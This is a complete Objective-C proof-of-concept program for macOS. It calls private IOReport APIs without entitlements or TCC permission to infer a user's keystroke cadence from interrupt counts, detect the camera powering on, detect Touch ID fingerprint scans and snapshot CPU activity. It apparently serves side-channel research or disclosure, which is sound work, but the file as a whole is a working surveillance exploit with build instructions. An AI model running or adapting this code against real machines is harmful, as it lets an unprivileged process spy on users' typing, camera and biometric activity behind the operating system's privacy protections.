/*
 * ioreport_sidechannel.m — IOReport Side-Channel Exploitation PoC
 *
 * Uses IOReport channels to detect:
 * 1. Keystroke timing via interrupt count changes
 * 2. Camera on/off via ISP power state changes
 * 3. Touch ID authentication events via Mesa channels
 * 4. GPU activity fingerprinting via context switch timing
 *
 * Build: clang -o ioreport_sidechannel ioreport_sidechannel.m -framework IOKit -framework CoreFoundation -framework Foundation -fobjc-arc -lIOReport
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <sys/time.h>

/* IOReport API */
extern CFDictionaryRef IOReportCopyChannelsInGroup(CFStringRef, CFStringRef, uint64_t, uint64_t, uint64_t);
extern void *IOReportCreateSubscription(void *, CFMutableDictionaryRef, CFMutableDictionaryRef *, uint64_t, void *);
extern CFDictionaryRef IOReportCreateSamples(void *, CFMutableDictionaryRef, void *);
extern CFDictionaryRef IOReportCreateSamplesDelta(CFDictionaryRef, CFDictionaryRef, void *);
extern int IOReportIterate(CFDictionaryRef, int (^)(CFDictionaryRef));
extern CFStringRef IOReportChannelGetChannelName(CFDictionaryRef);
extern CFStringRef IOReportChannelGetSubGroup(CFDictionaryRef);
extern int64_t IOReportSimpleGetIntegerValue(CFDictionaryRef, int);
extern uint64_t IOReportChannelGetChannelID(CFDictionaryRef);

static uint64_t now_us(void) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    return (uint64_t)tv.tv_sec * 1000000ULL + tv.tv_usec;
}

typedef struct {
    void *sub;
    CFMutableDictionaryRef channels;
} IOReportSub;

static IOReportSub create_sub(const char *group) {
    IOReportSub s = {0};
    CFStringRef g = CFStringCreateWithCString(NULL, group, kCFStringEncodingUTF8);
    CFDictionaryRef ch = IOReportCopyChannelsInGroup(g, NULL, 0, 0, 0);
    CFRelease(g);
    if (!ch) return s;

    s.channels = CFDictionaryCreateMutableCopy(NULL, 0, ch);
    CFMutableDictionaryRef sample = NULL;
    s.sub = IOReportCreateSubscription(NULL, s.channels, &sample, 0, NULL);
    CFRelease(ch);
    return s;
}

static CFDictionaryRef take_sample(IOReportSub *s) {
    return IOReportCreateSamples(s->sub, s->channels, NULL);
}

/* ============================================================
 * Side-Channel 1: Keystroke Detection via Interrupt Counting
 * ============================================================
 * HID interrupts fire on every keystroke. By monitoring interrupt
 * counts we can detect typing cadence without IOHIDDevice access.
 */
static void monitor_keystrokes(int duration_sec) {
    printf("\n=== Keystroke Detection via Interrupt Counts ===\n");
    printf("Monitoring for %d seconds. Type something to test.\n\n", duration_sec);

    IOReportSub intr = create_sub("Interrupt Statistics (by index)");
    if (!intr.sub) { printf("  Failed to subscribe\n"); return; }

    CFDictionaryRef prev = take_sample(&intr);
    if (!prev) { printf("  Failed to sample\n"); return; }

    int samples = duration_sec * 10; /* 100ms intervals */
    for (int i = 0; i < samples; i++) {
        usleep(100000); /* 100ms */

        CFDictionaryRef curr = take_sample(&intr);
        if (!curr) continue;

        CFDictionaryRef delta = IOReportCreateSamplesDelta(prev, curr, NULL);
        if (!delta) { CFRelease(curr); continue; }

        /* Look for HID-related interrupt deltas */
        __block int64_t hid_delta = 0;
        __block int64_t total_delta = 0;
        __block NSString *hid_source = nil;

        IOReportIterate(delta, ^int(CFDictionaryRef ch) {
            NSString *name = (__bridge NSString *)IOReportChannelGetChannelName(ch);
            NSString *subGroup = (__bridge NSString *)IOReportChannelGetSubGroup(ch);
            int64_t val = IOReportSimpleGetIntegerValue(ch, 0);

            if (val > 0 && [name containsString:@"First Level Interrupt Handler Count"]) {
                total_delta += val;
                /* Look for HID/MTP/keyboard-related interrupts */
                if (subGroup && ([subGroup containsString:@"mtp"] ||
                    [subGroup containsString:@"hid"] ||
                    [subGroup containsString:@"spi"] ||
                    [subGroup containsString:@"i2c"])) {
                    hid_delta += val;
                    hid_source = subGroup;
                }
            }
            return 0;
        });

        if (hid_delta > 0) {
            printf("  [%3d] HID interrupts: +%lld (total: +%lld) [%s]\n",
                i, hid_delta, total_delta,
                hid_source ? [hid_source UTF8String] : "?");
        }

        CFRelease(delta);
        CFRelease(prev);
        prev = curr;
    }

    CFRelease(prev);
    CFRelease(intr.channels);
}

/* ============================================================
 * Side-Channel 2: Camera Activity Detection
 * ============================================================
 * ISP power ups and interrupt counts reveal camera state
 * without TCC camera permission.
 */
static void monitor_camera(int duration_sec) {
    printf("\n=== Camera Activity Detection (TCC-Free) ===\n");
    printf("Monitoring ISP for %d seconds. Open/close camera to test.\n\n", duration_sec);

    IOReportSub isp = create_sub("ISP");
    if (!isp.sub) { printf("  Failed to subscribe to ISP\n"); return; }

    /* Take baseline */
    CFDictionaryRef baseline = take_sample(&isp);
    if (!baseline) return;

    __block int64_t base_powerups = 0, base_interrupts = 0, base_mem = 0;
    IOReportIterate(baseline, ^int(CFDictionaryRef ch) {
        NSString *name = (__bridge NSString *)IOReportChannelGetChannelName(ch);
        int64_t val = IOReportSimpleGetIntegerValue(ch, 0);
        if ([name isEqualToString:@"Number Power Ups"]) base_powerups = val;
        if ([name isEqualToString:@"Total Interrupts"]) base_interrupts = val;
        if ([name isEqualToString:@"Allocated Shared Memory"]) base_mem = val;
        return 0;
    });

    printf("  Baseline: powerUps=%lld interrupts=%lld mem=%lld\n",
        base_powerups, base_interrupts, base_mem);

    int samples = duration_sec * 2; /* 500ms intervals */
    for (int i = 0; i < samples; i++) {
        usleep(500000);

        CFDictionaryRef curr = take_sample(&isp);
        if (!curr) continue;

        __block int64_t cur_powerups = 0, cur_interrupts = 0, cur_mem = 0;
        __block int64_t cur_ontime = 0;
        IOReportIterate(curr, ^int(CFDictionaryRef ch) {
            NSString *name = (__bridge NSString *)IOReportChannelGetChannelName(ch);
            int64_t val = IOReportSimpleGetIntegerValue(ch, 0);
            if ([name isEqualToString:@"Number Power Ups"]) cur_powerups = val;
            if ([name isEqualToString:@"Total Interrupts"]) cur_interrupts = val;
            if ([name isEqualToString:@"Allocated Shared Memory"]) cur_mem = val;
            if ([name isEqualToString:@"ISP_CPU_PS On Time (ms)"]) cur_ontime = val;
            return 0;
        });

        BOOL changed = (cur_powerups != base_powerups ||
                        cur_interrupts != base_interrupts ||
                        cur_mem != base_mem);

        if (changed) {
            printf("  [%3d] CAMERA STATE CHANGE: powerUps=%lld(+%lld) interrupts=%lld(+%lld) mem=%lld onTime=%lldms\n",
                i,
                cur_powerups, cur_powerups - base_powerups,
                cur_interrupts, cur_interrupts - base_interrupts,
                cur_mem, cur_ontime);

            if (cur_powerups > base_powerups) {
                printf("       *** CAMERA POWERED ON ***\n");
            }
        }

        CFRelease(curr);
    }

    CFRelease(baseline);
    CFRelease(isp.channels);
}

/* ============================================================
 * Side-Channel 3: Touch ID Authentication Detection
 * ============================================================
 * Mesa events reveal biometric sensor activity (resets,
 * interrupts, captured images) without TCC.
 */
static void monitor_touchid(int duration_sec) {
    printf("\n=== Touch ID Authentication Detection ===\n");
    printf("Monitoring Mesa for %d seconds. Use Touch ID to test.\n\n", duration_sec);

    IOReportSub mesa = create_sub("Mesa");
    if (!mesa.sub) { printf("  Failed to subscribe to Mesa\n"); return; }

    CFDictionaryRef baseline = take_sample(&mesa);
    if (!baseline) return;

    __block int64_t base_resets = 0, base_interrupts = 0, base_images = 0;
    IOReportIterate(baseline, ^int(CFDictionaryRef ch) {
        NSString *name = (__bridge NSString *)IOReportChannelGetChannelName(ch);
        int64_t val = IOReportSimpleGetIntegerValue(ch, 0);
        if ([name isEqualToString:@"Total Resets"]) base_resets = val;
        if ([name isEqualToString:@"Total Interrupts"]) base_interrupts = val;
        if ([name isEqualToString:@"Captured Images"]) base_images = val;
        return 0;
    });

    printf("  Baseline: resets=%lld interrupts=%lld capturedImages=%lld\n",
        base_resets, base_interrupts, base_images);

    int samples = duration_sec * 4; /* 250ms intervals */
    for (int i = 0; i < samples; i++) {
        usleep(250000);

        CFDictionaryRef curr = take_sample(&mesa);
        if (!curr) continue;

        __block int64_t cur_resets = 0, cur_interrupts = 0, cur_images = 0;
        IOReportIterate(curr, ^int(CFDictionaryRef ch) {
            NSString *name = (__bridge NSString *)IOReportChannelGetChannelName(ch);
            int64_t val = IOReportSimpleGetIntegerValue(ch, 0);
            if ([name isEqualToString:@"Total Resets"]) cur_resets = val;
            if ([name isEqualToString:@"Total Interrupts"]) cur_interrupts = val;
            if ([name isEqualToString:@"Captured Images"]) cur_images = val;
            return 0;
        });

        int64_t d_images = cur_images - base_images;
        int64_t d_interrupts = cur_interrupts - base_interrupts;
        int64_t d_resets = cur_resets - base_resets;

        if (d_images > 0 || d_interrupts > 0 || d_resets > 0) {
            printf("  [%3d] TOUCHID EVENT: images+%lld interrupts+%lld resets+%lld\n",
                i, d_images, d_interrupts, d_resets);
            if (d_images > 0) {
                printf("       *** FINGERPRINT SCAN DETECTED ***\n");
            }
        }

        CFRelease(curr);
    }

    CFRelease(baseline);
    CFRelease(mesa.channels);
}

/* ============================================================
 * Side-Channel 4: CPU Activity Fingerprinting
 * ============================================================
 * CPU P-state time distribution reveals workload intensity.
 */
static void snapshot_cpu_activity(void) {
    printf("\n=== CPU Activity Snapshot ===\n");

    IOReportSub cpu = create_sub("CPU Stats");
    if (!cpu.sub) { printf("  Failed\n"); return; }

    CFDictionaryRef s1 = take_sample(&cpu);
    usleep(1000000); /* 1 second */
    CFDictionaryRef s2 = take_sample(&cpu);

    if (!s1 || !s2) { printf("  Sample failed\n"); return; }

    CFDictionaryRef delta = IOReportCreateSamplesDelta(s1, s2, NULL);
    if (!delta) { printf("  Delta failed\n"); return; }

    printf("  1-second CPU activity delta:\n");
    IOReportIterate(delta, ^int(CFDictionaryRef ch) {
        NSString *name = (__bridge NSString *)IOReportChannelGetChannelName(ch);
        NSString *subGroup = (__bridge NSString *)IOReportChannelGetSubGroup(ch);
        int64_t val = IOReportSimpleGetIntegerValue(ch, 0);

        if (val > 0 && subGroup && [subGroup containsString:@"Voltage State Time"]) {
            printf("    %s = %lld\n", [name UTF8String], val);
        }
        return 0;
    });

    CFRelease(delta);
    CFRelease(s1);
    CFRelease(s2);
    CFRelease(cpu.channels);
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        printf("=== IOReport Side-Channel Exploitation PoC ===\n");
        printf("All data accessible from UID %d without entitlements or TCC\n", getuid());

        int mode = 0; /* 0=all, 1=keystrokes, 2=camera, 3=touchid, 4=cpu */
        int duration = 10;

        if (argc > 1) {
            if (strcmp(argv[1], "keys") == 0) mode = 1;
            else if (strcmp(argv[1], "camera") == 0) mode = 2;
            else if (strcmp(argv[1], "touchid") == 0) mode = 3;
            else if (strcmp(argv[1], "cpu") == 0) mode = 4;
        }
        if (argc > 2) duration = atoi(argv[2]);

        if (mode == 0 || mode == 4) snapshot_cpu_activity();
        if (mode == 0 || mode == 1) monitor_keystrokes(mode == 0 ? 5 : duration);
        if (mode == 0 || mode == 2) monitor_camera(mode == 0 ? 5 : duration);
        if (mode == 0 || mode == 3) monitor_touchid(mode == 0 ? 5 : duration);

        printf("\n=== Complete ===\n");
    }
    return 0;
}
